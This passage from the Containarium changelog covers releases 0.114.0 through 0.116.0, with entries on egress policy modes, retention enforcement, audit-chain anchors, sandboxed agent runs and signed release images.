- **A narrow control-plane allow-list no longer cuts a box off from the host gateway** (#2994, part 1). Policies received through the control-plane policy sync are now stored with the `ALLOW_LIST_ONLY` egress preset, as the locally authored default is, so the host adds its own bridge gateway (DNS resolver, model gateway) to the allow-set. Before, a cloud-authored list that omitted the gateway left an enforced box without DNS. Synced policies still store `egress_mode` unset (follow `mode`): the synced message has no egress-mode field yet, so a separate egress soak mode cannot be driven from the sync path until that field is added upstream (#2976).

### Security

- **Build-time downloads are pinned and inventoried** (#2795, story 5 of #2649). `xcaddy` (Makefile, `scripts/setup-caddy.sh`, proxyproto e2e) is now a checksum-verified release binary via `scripts/install-xcaddy.sh` instead of `go install ...@latest`; `govulncheck` is pinned to `v1.9.0`; the `kind` binary in the k8s and helm lanes is sha256-verified; `scripts/build-webui.sh` uses `npm ci`; the release notes' quick-install line now points at the release tag's `hacks/install.sh`, not `main`. `docs/security/BUILD-SUPPLY-CHAIN.md` lists every build-time fetch and how it is pinned, and `scripts/ci/check-build-fetches.sh` (workflow-lint lane, with a seeded self-test) fails on an unlisted fetch, any `@latest`, or a project-level `npm install`.

## [0.116.0] - 2026-10-24

### Upgrading

- **Retention windows above 36,500 days are rejected, and legal-hold org ids are trimmed** (#2933, #2875 review follow-up; upgrade handling in this release's follow-up).
  - **The cap.** `containarium retention policy set` and `SetRetentionPolicy` answer `INVALID_ARGUMENT` for a window outside 1–36,500 days (100 years). The Postgres store enforces the same bound with a `CHECK` constraint.
  - **Trimming.** An org id is trimmed before it is stored or matched, so `" org-a"` and `"org-a"` are one hold.
  - **What the first start after upgrading does.**
    - Windows: a window stored above the cap by an earlier release is clamped to 36,500 days. The clamp bumps the policy revision, with `updated_by` set to `containarium-upgrade`. Startup no longer fails the constraint check, which would have left every retention call `UNAVAILABLE`.
    - Holds: a hold stored with a padded org id is re-stored under the trimmed id, so it can be released by that id and the sweepers match it against record org ids. If several stored ids trim to the same org, the earliest hold is kept and the others are removed. The org stays held.
    - Blank hold ids: a hold whose org id is empty once trimmed is quarantined. It stays active under `quarantined-blank-org-id-<hash>`, so an admin can see it in `retention hold list` and release it. It is not dropped, because while any hold is active, records with no org are held.
  - **Every change is audited** (Q31). Each change made by this step is logged and recorded in a new table, `retention_upgrade_events`, in the same transaction as the change. A removed hold's record keeps its reason, setter and time. Once the daemon's audit store is wired, each record becomes an audit entry by `containarium-upgrade`:
    - `retention.policy.clamp`
    - `retention.hold.normalise`
    - `retention.hold.merge`
    - `retention.hold.quarantine`

    A record whose audit write fails stays pending for the next start. On a daemon with no audit store, the records wait in the table.
  - **Concurrent starts.** Daemons starting at the same time serialize this step, so it runs once.

### Fixed

- **A retention policy set that waited for another set reported stale windows** (#2875 review follow-up). On Postgres, a `SetPolicy` that waited on the policy row lock built its `Previous` and `Current` policies, and so its `retention.policy.set` audit detail, from windows read before the wait. The windows the other set had just committed were missing. The stored windows were always right. The set now takes the row lock in a statement of its own and reads the windows afterwards.

### Added

- **Orchestrator and freeform crews can run an explicit task graph** (#2805, #2839). `crew run <crew-id> --plan <file> --concurrency <n>` (also over gRPC and HTTP) validates the whole graph before any box is provisioned, then runs ready nodes concurrently (five by default, configurable). A node starts only after all its dependencies succeed; a failed node blocks its dependents while independent branches finish. Pipeline crews and crews without a graph behave as before.
- **A default egress allow-list for tenants with no stored network policy** (#2577, stage 1 of the staged default-deny plan). Such a tenant used to run an empty allow-list in `log_only`, so every outbound flow was logged as a would-deny. It now runs a built-in list (git hosts, language registries, OS mirrors, and the box's DNS resolver), still `log_only` for both modes: nothing is dropped, and a stored policy always replaces it. Add the model gateway and control plane with `CONTAINARIUM_NETWORK_DEFAULT_EGRESS_DOMAINS` / `_CIDRS`; `CONTAINARIUM_NETWORK_DEFAULT_EGRESS=off` restores the empty fallback. This is not "default-deny egress": arming `enforce` per tenant and the CI proof are later stages. The daemon now also resolves the list's names on each refresh, so it needs DNS reachability for them; the first resolution happens in the refresh loop, off the startup path, so a host with slow or no DNS does not delay daemon start. A stored policy that fails validation is skipped, and its tenant runs the default list.

### Fixed

- **The sentinel's per-primary auth health no longer lets another daemon clear a primary's 401** (#2892 follow-up). Any authenticated request from a primary's address used to reset its `failures_since_success`, so a healthy daemon on the same host or NAT could hide a primary still signing with the wrong secret. Only the primary's own authenticated registration, heartbeat or deregister clears it now. The runbook and design doc now say that only primaries registered over HTTP are listed; a primary promoted by a tunnel handshake never is. A test now covers every daemon-AUTH route (`/sentinel/ca`, `/sentinel/peer-cert` and `/sentinel/fetch-release` were not pinned).

- **A data race in a sentinel failback test no longer turns the `-race` unit lane red** (#2963). `TestFailback_AFailedSwitchLeavesThePrimaryAndRetries` read its captured log buffer while a goroutine left over from an earlier tunnel test was still logging into it through the process-global logger. The test now captures into a mutex-guarded buffer. Test-only; no production code changed.

## [0.115.0] - 2026-10-24

### Upgrading

- **A crew member whose `agent-runtime` doesn't start now fails the crew run instead of stalling** (#2936). Before this release a member box whose image did not ship `agent-runtime`, or whose runtime crashed on launch, left `RunCrew` waiting with no error. It now returns `FailedPrecondition` (runtime missing) or `Internal` naming the member and box, with a scrubbed tail of the box's runtime log. Before upgrading, make sure every crew member's image ships `agent-runtime`, and that callers treat a failed crew run as final rather than retrying it.

- **A custom BPF object must be rebuilt for `egress_mode`** (#2970, #2987). Release builds embed a matching object, so most installs need nothing. If you set `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` to an object built before 0.115.0, it loads but ignores `egress_mode`: a policy with `egress_mode` different from `mode` is enforced as `mode`, while `network-policy status` reports the requested egress mode. Rebuild the object from this release (`make build-bpf`) before setting `egress_mode` on any policy; #2987 tracks detecting this at load time.

### Added

- **Test and runbook follow-up for `audit verify-anchor` after a retention purge** (#2989, from the review of #2985). A new test plants a bucket object below the chain base with an empty local anchor file and requires `verify-anchor` to fail with the missing-locally rule; the command-level test now asserts which rule fired, not only the message. The operator runbook now says that a rewritten chain base cannot be told from a legitimate purge by the database alone, and that the comparison with the anchor bucket is the check. No behavior change.

- **`containarium network-policy status <tenant>` reports what the daemon actually loaded** (#2971). A new admin-only `GetNetworkPolicyStatus` RPC (`GET /v1/network-policies/{tenant}/status`) returns, per tenant on this daemon, the effective mode and egress mode as written into the kernel (after the host's `CONTAINARIUM_NETWORK_POLICY_ENFORCE` guard), whether enforcement is armed on this host, how many of the tenant's running boxes have the policy loaded (and how many do not), `last_reconciled_at` (the end of the daemon's last successful reconcile pass, refreshed about every 10s; not the time the policy last changed), and the traffic the eBPF policy does not decide: `IPV6` always (the program checks IPv4 only), `DOMAIN_REFRESH_LAG` when the loaded policy has domain entries, and `KERNEL_UNSUPPORTED` reserved for the host kernel check (#2972). It reads the enforcer's applied state, never the stored request: with no enforcer running, before the first reconcile pass, or with no box of the tenant loaded, the modes are reported as unknown. The state is `LOADED` only when every running box of the tenant has the policy; when some do not it is `PARTIALLY_LOADED`, which keeps the modes of the loaded boxes but says the tenant is not fully covered. When no reconcile pass has succeeded for more than three reconcile intervals (the reconciler is stalled, e.g. it cannot read the containers or the policy store), the state is `STALE`: the modes and box counts are unknown and `last_reconciled_at` shows how old the last good pass is.

- **Host posture reports whether the kernel supports egress enforcement** (#2972). The advisory host-posture section now includes `egress: kernel >= 6.6`, so it appears in `containarium doctor`, `containarium cloud enroll`, `containarium pool join` and the daemon's host status report: the running kernel release and a pass/fail for TCX attach support (kernel 6.6 or newer, per `docs/architecture/coding-cli-egress-allowlist.md`). A release that cannot be read or parsed is reported as `kernel_version_unknown`, never as a pass; the check is not required: it does not change any exit code, and `self_check_ok` in the status report is unaffected. Hosts on a kernel older than 6.6 now list one more unmet advisory posture item. The parser is exported as `hostcheck.KernelSupportsTCX(release) (supported, known)` for the network-policy status report to use. Not included yet: the `KERNEL_UNSUPPORTED` uncovered reason in the applied-state report.

- **A purge of the hash-chained audit log writes a `retention.sweep.result` entry naming the chain base it ended on** (#2979, follow-up to #2878). The `retention.sweep` entry is written before a purge and can name only the base the purge started from, so it now carries `previous_base_id`; after a purge that removed rows, a second content-free entry, `retention.sweep.result`, records the new `base_id`, the previous one and the rows removed per class. A failure to write the second entry is logged and noted on the report; the purge is already committed and is not undone or failed. A purge that removed nothing, and a dry run, write no result entry. The data-flow doc and the operator runbook now also say that the base can outlive these entries, because admin events age out at the gateway-logs window, and what to export to keep the record longer. Whether admin events should get a longer window is left as an open decision on #2979; no window changed.

- **Retention for the hash-chained audit log: prefix purge with a stored chain base** (#2878, slice D of #2576; also closes #2420). In enforce mode the sweep now removes the oldest `audit_logs` rows (gateway logs and SSH session records, and any other action inside the prefix), only below the lowest of the latest published anchor (the lower of the local file's and the bucket's checkpoint), the first row not yet past its class window, and the oldest row a legal hold keeps (while any hold is active, rows with no org count as held). The anchored row and everything after it are never removed, and nothing is purged with no readable anchor or when the anchored row no longer matches it. Each batch stores the **chain base** (id and hash of the last purged row, new `audit_chain_base` table) in the same transaction as its deletes. `containarium audit verify` starts from the base and says so; `audit verify-anchor`, including `--anchor-bucket`, treats checkpoints below the base as purged rather than deleted. `retention report` lists both classes as counted and shows the base and what bounded the purge. The sweep takes the same SHARE lock on the holds table as slice C and refuses to run without an audit store. Not included: archiving rows before removal (open decision on #2420).

- **Retention enforce mode: the sweeper deletes records past their window, for the stores outside the hash chain** (#2877, slice C of #2576). A new admin-only mode, `DRY_RUN` (the default) or `ENFORCE`, is read and set with `containarium retention mode get|set --mode enforce|dry-run` (`GET`/`PUT /v1/retention/mode`, stored in the new Postgres table `retention_mode`). In `ENFORCE` the hourly sweep permanently deletes the records past their class window that no legal hold keeps, in `agent_tasks`, `agent_task_results`, `crew_runs`, `traffic_connections` and `traffic_aggregates`; while any hold is active no record with no org is deleted (Q21 on #2727), and the existing shorter windows (run journals, traffic cleanup) are untouched (Q23). Deletion is bounded (batches of 1000 rows, at most 100000 per store per sweep); each batch repeats the age test and takes a `SHARE` lock on the holds table, so a hold being placed either stops the batch or waits for it. A store that could not be deleted from is reported with a `not removed:` note. A switch writes a `retention.mode.set` audit entry naming the caller and is refused if that entry cannot be written. `ENFORCE` is refused (`FAILED_PRECONDITION`) on a daemon with no audit store, and a sweep on such a daemon deletes nothing even if `ENFORCE` was stored earlier, so nothing is deleted unrecorded. An enforced sweep that has something to delete writes one `retention.sweep` entry (actor `retention-sweeper`, per-class counts, never content) before it deletes anything, and deletes nothing if that write fails; a sweep with nothing eligible writes none. `retention report` now shows what the last sweep removed (`REMOVED`), and `--refresh` stays a count-only preview that never deletes. A `crew_runs` row holds a prompt and a response and is deleted once past the longer of the two windows, so the shorter window is not honored for those rows (default proposed on #2877, open for decision). The hash-chained `audit_logs` classes and evidence bundles are still not swept (#2878, #2879). See `docs/security/DATA-FLOW-AND-RETENTION.md`.

- **ZFS storage pools now export `storage_pool.zpool_capacity_percent` and `storage_pool.fragmentation_percent`** (#2853, follow-up to #2823). Incus exposes neither ZFS fragmentation nor the pool's raw `CAP` as `zpool list` reports it, and a heavily fragmented pool slows and stalls writes well before used bytes reach the 85% and 95% fill thresholds. For each pool with the `zfs` driver the daemon now also runs `zpool list -Hp -o name,cap,frag <pool>` and records both gauges under the same `pool` and `backend.id` labels as the used/total ones. The zpool name comes from the pool's `zfs.pool_name` (the part before any `/`), not its `source`, which can be a dataset or a loop-file path. Every read has its own 3s deadline and the reads run in parallel, so a hung `zpool` costs the tick at most one deadline and never delays or fails the Incus reading; a `zpool` stuck past its deadline is not stacked with a second one on the next tick. Non-ZFS pools, hosts without the `zpool` binary, a failing `zpool` and peers' pools simply get no zpool gauges (a failure is logged once per streak, with `zpool`'s own first stderr line). Fragmentation is exported only when `zpool` reports it (not `-`). No built-in alert is added for it; the thresholds for "high fragmentation and high capacity" are an operator decision (custom alert rules on the new series work as for the fill gauges).

- **A separate enforcement mode for the egress allow-list** (#2970). The tenant network policy gains `egress_mode` (`LOG_ONLY` | `ENFORCE`), and `containarium network-policy set` gains `--egress-mode`. It applies only to a flow whose destination is outside the egress allow-list (`egress_cidrs` plus resolved `egress_domains`); `mode` keeps governing the cross-tenant, intra-tenant, metadata, virtual-patch and signature checks. With `--mode enforce --egress-mode log_only` a narrower allow-list can be soaked in log-only while traffic to another tenant is still dropped. Unset (the default, and every existing policy) follows `mode`, so nothing changes until it is set; an older daemon ignores the field. The daemon-wide `CONTAINARIUM_NETWORK_POLICY_ENFORCE` guard downgrades `ENFORCE` to `LOG_ONLY` for both modes. In the eBPF program the mode takes the `policy_cfg` struct's former pad byte, so the map value stays 8 bytes, and the Postgres policy store gains an `egress_mode` column (added in place on start). `get`/`list` output shows the egress mode. Each deny event now carries the verdict the program actually applied (in the former pad of `deny_event`, size unchanged), so the audit action (`deny_dropped` vs `deny_logged`), the `"dropped"` detail, the daemon log line and the threat-detection hook stay correct when the two modes differ; an event from an older object falls back to the tenant's `mode`.

- **A box-side toolchain report for every run** (#2954). The run's own shell wrapper records which tools were available to a run in a `<name>.tools` sidecar, written atomically before the exit sidecar and whatever the engine's exit status. No model is involved, so it costs no tokens and a run that dies on its usage limit still reports. It works in two phases so it never delays the engine: **before** the engine starts it only resolves each allowlisted tool on PATH and records an opaque fingerprint of the binary (a checksum of its path, size and mtime), executing nothing (the engine started 49 ms after the wrapper on a real Linux box); **after** the engine exits it runs each present tool's own version command **in parallel**, each under a short `timeout` (so the exit sidecar waits about as long as the slowest tool, not the sum; and with no `timeout` binary no version command is run at all, so nothing can hold a finished run open), and records the first printable line (capped, and with any filesystem path removed, because tools such as pip print where they are installed and a path can carry the box user's name) and a location class (`system` or the run user's home), never a path. The allowlist is fixed (go, node, npm, pnpm, yarn, tsc, python3, pip3, buf, protoc, staticcheck, make, git, gcc, rustc, cargo, java, jq, curl). `ListBoxRuns` returns a typed `BoxRun.tools` list (`BoxRunTool` with `BoxRunToolProvenance`: present at start, added during the run, changed during the run, from comparing the two fingerprints; and `BoxRunToolLocation`), re-sanitised on the daemon side because the sidecar is a file the box's user can write. `containarium code runs` and the MCP `code_runs` tool print them under the table, labelled "measured on the box". They say what was available, not what was used. A run with no readable sidecar lists no tools. Where `stat` has no `-c` the fingerprint degrades to the path alone.

- **`audit verify-anchor` can check the bucket's copy of the anchors** (#2881, slice B of #2560). `containarium audit verify-anchor --anchor-bucket gs://<bucket>[/<prefix>]` (default `CONTAINARIUM_AUDIT_ANCHOR_BUCKET`, the variable the daemon already reads) compares every checkpoint in the bucket with the database and with the local anchor file. A root that differs, a bucket checkpoint the local file lacks, a checkpoint above the database's highest row id (an object planted to hide the real latest anchor), or an object whose content does not match its name exits non-zero; local checkpoints newer than the bucket's latest are still compared with the database (a mismatch fails) and warned about because the bucket does not vouch for them; a bucket without a locked retention policy is a warning with exit 0. With no bucket configured the command is unchanged. `docs/security/CLAIMS.md` and the operator security runbook state what the bucket proof does and does not protect against. Closes #2560.

- **Model-gateway calls are recorded per run and returned with the run log** (#2928). The gateway records one typed `GatewayCall` per proxied model call, keyed by the run id in its token: provider, model, the key owner's *type* (org, member, or the operator's fallback key; never an id or a key), the HTTP status or a transport error class (dial, TLS, timeout, cancelled, no key), the time to the response headers, and the member (skill). `TailRunLog` returns the calls for the member being read in `gateway_calls`, resumable by `gateway_after_seq` / `gateway_next_seq`, so a refused credential shows as "Model call refused: credential invalid (401)" instead of `command exited with code 1`. The journal stays single-writer: the events are held by the daemon, not written to the journal file, and `containarium crew logs` places each before the first journal line that is later than it, never inside a line. The `crew_logs` MCP tool returns them after the chunk. Events live in daemon memory (500 per run, 24 hours after the last call) and do not survive a daemon restart. Readers that predate the fields ignore them.

- **Dry-run retention sweeper and `containarium retention report`** (#2876, slice B of #2576). A new admin-only `GetRetentionReport` RPC (`GET /v1/retention/report`, `?refresh=true` counts now) returns, per data class and store, how many records are past the class window, how many a legal hold keeps, and how many an enforcing sweep would remove. The daemon counts at start and then hourly and keeps the last report. It counts the agent task queue (`agent_tasks`, `agent_task_results`), crew runs (`crew_runs`, once per class) and the traffic logs (`traffic_connections`, `traffic_aggregates`). While any legal hold is active, records with no org attribution count as held (Q21 on #2727). The hash-chained `audit_logs` classes and evidence bundles are listed as "not swept" with the slice that handles them (#2878, #2879). **The sweeper only counts: it has no delete path and nothing is removed.** The report is also available as `containarium retention report [--refresh]`. See `docs/security/DATA-FLOW-AND-RETENTION.md`.

- **What an unprivileged platform-started run may do now follows its tool-access level** (#2944, slice 2). For a box with a recorded level the daemon appends the policy to the run command as CLI flags: `--restricted` (the agent CLI then reads no user or project settings, so the run user's home and the cloned repository cannot add allow rules or hooks), `--tools`, and `--allowedTools` for the level. `none` gets the file tools, git without `push`/`remote`, a few read-only shell words and the skills fetch tool; `build-tools` adds go, npm/pnpm, make, buf, protoc and staticcheck; `full-sudo` adds `sudo` and also installs a validated `visudo` rule for the run user, which is removed again on the next run once the level is lowered. An unknown level, or an engine other than Claude Code (the flags are CLI-specific), refuses the run before anything is changed instead of starting it without a policy. Nothing is written to `/etc`, so the owner's own sessions are unaffected. A box with no recorded level is unchanged.

- **Platform-started runs execute as an unprivileged user once a tool-access level is recorded** (#2944, slice 1b). `StartBoxRun` reads the box's recorded level (slice 1a); with none recorded it behaves exactly as before. With any level recorded, the daemon (as root) creates a dedicated `ctn-run` user on first use (no password, private home, out of the sudo/docker/podman groups), makes the run directory writable by it, stages the non-Claude configuration a run reads into its home (the agent CLI as a dereferenced copy, the MCP config, settings, git credential config and skills with the owner's home path rewritten, and the platform's own box credential, written atomically), and runs the spawn and the run record as that user. **The platform never reads, copies, refreshes or stores a Claude login** (Anthropic's terms forbid a platform collecting, storing or intermediating one): the run user signs in once, as itself, through Anthropic's own flow, and before a run the daemon only checks that with the existing credential-status probe. A run user that was never signed in, or whose sign-in has expired, refuses the run with `FailedPrecondition`, the exact command the box's owner runs to sign in again, and a typed `google.rpc.PreconditionFailure` reason (`RUN_USER_NOT_SIGNED_IN` or `RUN_USER_SIGN_IN_EXPIRED`) that survives the REST gateway, so the caller can tell the owner without matching on text. The owner's login keeps its sudo and is untouched. A failure to read the level or the sign-in state refuses the run instead of silently running it as the owner. Not yet in place: the per-level policy flags and the `full-sudo` sudoers rule (#2951) and the managed toolchains.

- **Record a per-box tool-access level for platform-started runs** (#2944, slice 1a). New `SetContainerToolAccess` RPC (`POST /v1/containers/{name}/tool-access`), a `tool_access` field on the container view, and `containarium tool-access set|get|clear <username>` (levels `none`, `build-tools`, `full-sudo`). The level is stored on the Incus container config (`user.containarium.tool_access`), so it survives a daemon restart with no separate store; an absent or unrecognised value reads back as "none recorded" and never grants anything. This change only RECORDS the level: nothing reads it yet, so a platform-started run behaves exactly as before. Applying it to the run path (a separate unprivileged run user, a root-owned policy file, sudo only for `full-sudo`) follows in later slices.

### Changed

- **Review follow-ups for the stack and podman status work** (#2858, #2859, #2860). `containarium` clients (REST and gRPC) now copy `podman_enabled` into the container info they return (the REST decode and the converters previously dropped it, so remote readers always saw `false`); a test pins that `create --force --stack <unknown>` fails on the stack before `--force` looks for or deletes the existing box (local mode); and the K8s backend is pinned to report `PodmanEnabled: true`. (Known gap closed by #2952, below.) Boxes created through paths other than `Create` have no recorded podman flag and report `true`.

- **`create` rejects an unknown `--stack` before creating anything** (#2860). `CreateContainer` returns `INVALID_ARGUMENT` naming the unknown id and listing the valid ones, instead of silently creating a box with nothing installed. A create routed to a peer backend is validated by that backend against its own catalog. In local mode the CLI checks the stack before `--force` deletes the existing box; against a daemon, `--force` still deletes before the daemon validates (tracked in a follow-up).
### Fixed

- **A failed create no longer leaves its host jump-user account behind, and the tenant guard no longer fails a pass over a box that was just rolled back** (#2850, the two fixable parts; the report's regression question on an upgraded host stays open). `Manager.Create` starts the host account in a goroutine that none of the later failure returns waited for, so a create that failed at the network wait (or at package install, user seeding, key add or git fetch) removed the container and left the `useradd` account, and could even have the account created after the rollback ran. Every failure after that point now goes through one `abortCreate`: it removes the container, waits (bounded, 2 minutes) for the account step to finish, and removes the account only if it did not exist when the create started, so an account that was already there is never touched. A failure to remove it is logged and never replaces the real cause. Separately, the tenant guard's pass listed the boxes and then attached each NIC, so a box deleted in between failed the whole pass with `dataset does not exist`. A failed NIC write is now re-checked against the host (a few spaced tries when the error says the dataset or instance is gone): an instance that is no longer listed is skipped, neither an entry nor a pass failure, while an instance that is still listed keeps reporting its error.

- **A crew member whose serve mode fails to start now fails the crew run, naming the member and its box** (#2936). `startServeMode` backgrounded `agent-runtime`, logged any launch failure and returned nothing, so `RunCrew` carried on as if the member were serving and the run stalled later with no link to the cause (the reason sat in the box's own `/var/log/agent-runtime.log`, which nothing read). It now returns an error: the launch goes through `ExecWithExitCode`, then the daemon polls the member's `/agent-card` on `:8674` from inside the box (bash `/dev/tcp`, so no `curl` is needed) for up to 30s. If it never answers, the error carries the last 2 KiB of that log, scrubbed and capped like every other in-box error. A runtime that is not in the box image (exit 127, incus "Command not found", or `command not found` in the log) is `FailedPrecondition`; anything else is `Internal`. The failed member's own lease (gateway token, seed, checked-out repo) is ended before the error is returned, since `runCrew` only ends the leases of members that provisioned. `RunCrew` reports a run that failed for the missing-runtime reason as `FailedPrecondition`; every other provisioning failure, an engine refusal included, is still `Internal`. A healthy crew pays the wait once per member (typically about a second).

- **`create --force` against a daemon no longer deletes the existing box for a request the daemon would reject** (#2925). The client deleted first, so `create --force --stack typo`, an out-of-range TTL, an image the allowlist refuses, or a placement/capacity failure left the user with no box at all. `CreateContainerRequest` has a new `dry_run` field: the daemon runs every pre-flight check the real create would (bounds, stack id, TTL and idle-stop ranges, encryption wiring, pool placement, ssh keys, image policy, CPU admission) with the same errors, and returns before it provisions anything or keeps a CPU reservation. The response echoes `dry_run`. `--force` calls it first and deletes only after it passes; on a rejection the box is left in place and the error says so. A create bound for a peer backend is checked by this daemon only and is not forwarded (an older peer would ignore the field and really create the box); the peer's own checks are #2952. Against a daemon that predates the field the pre-flight fails closed (nothing is deleted). `--isolation` and the git-source flags are also parsed before the delete now.

- **A `--pool` create that placement routes to a peer is now checked against that peer's stack catalog** (#2952). The stack check ran before placement, so a stack defined only on the peer was wrongly rejected, and a stack this daemon knows but the peer does not got as far as allocating encrypted tenant storage before the peer refused it. Placement now runs first (it only chooses a backend and provisions nothing), then the receiving daemon reads the target peer's `GET /v1/stacks` and rejects an unknown stack with `INVALID_ARGUMENT`, naming the backend and its valid stacks, before any storage is created or anything is forwarded. The same applies to an explicit `backend_id` and to a dry run. If the peer's catalog cannot be read, or is empty, the create is forwarded as before and the peer validates it itself. The catalog is read with an ordinary `GET /v1/stacks`, so it works against peers of any version; a dry run is still never forwarded to a peer.

- **`internal/cmd` tests no longer read the developer's real credential store** (#2922). `TestCanonicalServerAddr_SchemelessResolvesToStoredURL` failed in package order on a machine with real credentials, and its failure output printed the real token. The test binary now runs with `HOME` and the `CONTAINARIUM_*` environment replaced by a throwaway directory, `withTempHome` resets the flag globals on the way in as well as out, a guard test fails if the credential store resolves outside the temp dir, and no assertion in the package prints a token (a short hash is printed instead).

## [0.114.3] - 2026-10-22

### Fixed

- **A skill box with no `agent-runtime` is reported as `FailedPrecondition` (runtime missing) on a real incus host, not as a generic exec failure** (#2931). Incus converts exit statuses 127 and 126 into exec errors ("Command not found" / "Command not executable"), so the exit-127 check added in 0.114.1 never fired outside unit tests; those errors are now recognised as a missing runtime. The run-lease e2e lane's warm-up accepts that outcome too, which it relies on whenever the recipe's best-effort runtime install does not land.

## [0.114.2] - 2026-10-22

### Upgrading

- **`v0.114.0` and `v0.114.1` have no daemon image, so a Helm install of those chart versions cannot pull it.** `containarium-daemon.yml` was rejected by GitHub on both tags (two job-level `permissions:` blocks), so `ghcr.io/footprintai/containarium:v0.114.0` and `:v0.114.1` were never built or signed, and the release's Helm install-and-upgrade check failed at "Wait for the exact release images". The binaries, the other images and the PyPI distro of both releases are published normally. Upgrade to `0.114.2`, the first release since 0.113.0 whose tag builds the daemon image.

### Fixed

- **The daemon image workflow is valid again, so a release tag builds and signs `ghcr.io/footprintai/containarium`.** `containarium-daemon.yml` had two job-level `permissions:` blocks after #2909 and #2866 each added one, which GitHub rejects as a whole: the workflow did not run at all on the `v0.114.0` tag, so that release has no daemon image. The two blocks are merged into one (`contents: read`, `packages: write`, `security-events: write`, `id-token: write`). actionlint reports the duplicate (`key "permissions" is duplicated in "daemon" job`) and passes on the fixed file.

### Internal

- **The agent-skill run-lease e2e lane works with failed runs reported as failed** (#2931). Its warm-up run accepts the 500 that names an in-box agent failure (the lane runs with a dummy provider key, so the real agent always fails upstream), and its stub `agent-runtime` writes a minimal `artifact.json` before exiting so the measured runs are real successes. Without this, the release-blocking lane failed at warm-up on v0.114.1.

## [0.114.1] - 2026-10-22

### Upgrading

- **A box without `agent-runtime` now fails `RunAgentSkill` instead of returning OK with an empty artifact** (#2931). Before this release a skill run on a box image that does not ship `agent-runtime` (or whose in-box agent failed for any reason) was reported as a successful run with no output. It now returns `FailedPrecondition` when the runtime is missing and `Internal` for any other in-box failure, with the engine's own reason. A REST caller sees a 4xx/5xx where it used to see 200. Before upgrading, make sure every image you run skills on ships `agent-runtime`, and that callers treat a non-2xx run response as a failed run, not as a transient error to retry.

### Fixed

- **A failed agent skill run is reported as failed, with the engine's own reason** (#2931). When the in-box `agent-runtime` exited non-zero, the daemon returned `in-box runtime did not run on <box>: command exited with code 1` without reading `artifact.json`, where the runtime had already written the real error (for example an engine whose provider rejects the credential: `upstream 401: API key not valid`). `RunAgentSkill` then logged that and returned OK with an empty `artifact_json`. The daemon now reads `artifact.json` on a non-zero exit and puts its `error` in the returned error, redacted (JWTs, bearer tokens, provider API keys, `key=value` secrets) and capped at 1 KiB. `RunAgentSkill` returns `INTERNAL` for a failed run and `FAILED_PRECONDITION` when the box has no `agent-runtime` (exit 127), naming the run id in both. It no longer reports a failed run as a success. The "image may not ship it yet" log hint now shows only for that missing-runtime case. A tracker-dispatched run records the same reason as its failure.

## [0.114.0] - 2026-10-22

### Added

- **The sentinel's `/status` reports per-primary auth health** (#2892). `primary_auth_health` lists, per primary, whether its last request to a daemon-AUTH route (registration, heartbeat, `/sentinel/ca`, `/sentinel/peer-cert`, `/sentinel/fetch-release`, `/sentinel/keys/resync`) authenticated (`ok`) or got 401 (`failing_401`), with the time of the last success and failure. An AUTH secret mismatch after a partial rotation is now visible without reading logs. It holds nothing derived from the secret (no hash, no fingerprint). A primary appears only after one of its requests authenticates, and a 401 counts against it only when it comes from the source address that primary last authenticated from, never by the pool name in the request; every other 401 bumps `unattributed_auth_failures`. At most 256 primaries are tracked, for 24 hours after they were last heard from.
- **Installing a stack on a running box records it** (#2859). A successful `InstallStack` of a dev stack writes `user.containarium.stack`, so list/get report it; a second stack replaces the first (`Container.stack` is a single value). Base scripts (the startup timezone reconcile runs one in every box) never record, and a failed install leaves the value alone. A failure to write the key is logged, not returned, after one retry (on any error, since there is no typed conflict error).
- **`CONTAINARIUM_GATEWAY_NO_GLOBAL_KEY_FALLBACK=1` stops the model gateway billing a tenant's calls to a daemon-global provider key** (#3028). A token carrying a `key_owner` normally falls back to `<PROVIDER>_API_KEY` when its owner has no key of its own. With the option set it resolves through its owner or is refused up front, with or without a key resolver wired. Unset keeps today's behaviour, which a self-hosted daemon running on one global key relies on. Tokens without a `key_owner` are unaffected. Engine readiness follows the same rule, so a skill run whose owner has no key is refused up front (`FailedPrecondition`, `ListAgentEngines` shows the engine not ready) instead of being admitted on a global key the gateway will not spend.
- **`on_behalf_of_org_id` on `RunAgentSkillRequest` and `RunCrewRequest` attributes a run's model key to an organization** (#2921). The skill box is shared across runs, so its `cloud_org_id` label cannot say whose run it is; a run fell back to the calling identity's key owner and never found the org's registered key. With the field set, the run's gateway token carries `org:<id>` and spends that org's key. Only a service credential holding the new literal `agents:run-for-org` scope may set it (the wildcard and an unscoped admin token do not); anyone else is `PermissionDenied`. Unset keeps today's behaviour.
- **`CONTAINARIUM_GATEWAY_NO_GLOBAL_KEY_FALLBACK=1` stops the model gateway billing a tenant's calls to a daemon-global provider key** (#2920). A token carrying a `key_owner` normally falls back to `<PROVIDER>_API_KEY` when its owner has no key of its own. With the option set it resolves through its owner or is refused up front, with or without a key resolver wired. Unset keeps today's behaviour, which a self-hosted daemon running on one global key relies on. Tokens without a `key_owner` are unaffected. Engine readiness follows the same rule, so a skill run whose owner has no key is refused up front (`FailedPrecondition`, `ListAgentEngines` shows the engine not ready) instead of being admitted on a global key the gateway will not spend.
- **Opt-in daemon self-restart when core Postgres comes back** (#2824, follow-up to the bounded startup in 0.110.0). A daemon whose startup Postgres check failed serves DEGRADED until it is restarted. With `CONTAINARIUM_RESTART_ON_POSTGRES_RECOVERY=1` (off by default) it now restarts itself once Postgres is reachable again, so every database-backed store is wired through the normal startup path: a watcher pings Postgres (backing off from 5 s to 60 s), and after 3 consecutive successful pings and at least `CONTAINARIUM_POSTGRES_RECOVERY_MIN_UPTIME` (default `2m`) of uptime it shuts the daemon down gracefully and exits with status 75. Any failed ping resets the count, and a daemon whose startup check passed never exits for this. Needs a supervisor that restarts a non-zero exit: every unit this repository ships has `Restart=on-failure`; a custom unit must not list 75 in `SuccessExitStatus=`. The operator runbook has the details.
- **Release container images are signed with keyless cosign, by digest, and verified in the job that pushes them.** `ghcr.io/footprintai/containarium`, `containarium-otel-sidecar`, `containarium-sshpiper`, `containarium-agent-box` and `containarium-model-gateway` are signed right after the push (GitHub OIDC to Fulcio, cosign v3.1.3, the same installer as the release-file signatures), and the step runs `cosign verify` pinned to the pushing workflow at the release tag (`https://github.com/FootprintAI/Containarium/.github/workflows/<workflow>.yml@refs/tags/<tag>`, issuer `https://token.actions.githubusercontent.com`), failing the job on a mismatch. Tag pushes only; a rehearsal signs nothing. The signed digests and verify output are kept as `image-signature-<image>` workflow artifacts. The signature covers the image index; see `docs/security/VERIFYING-RELEASES.md` for the verify command.
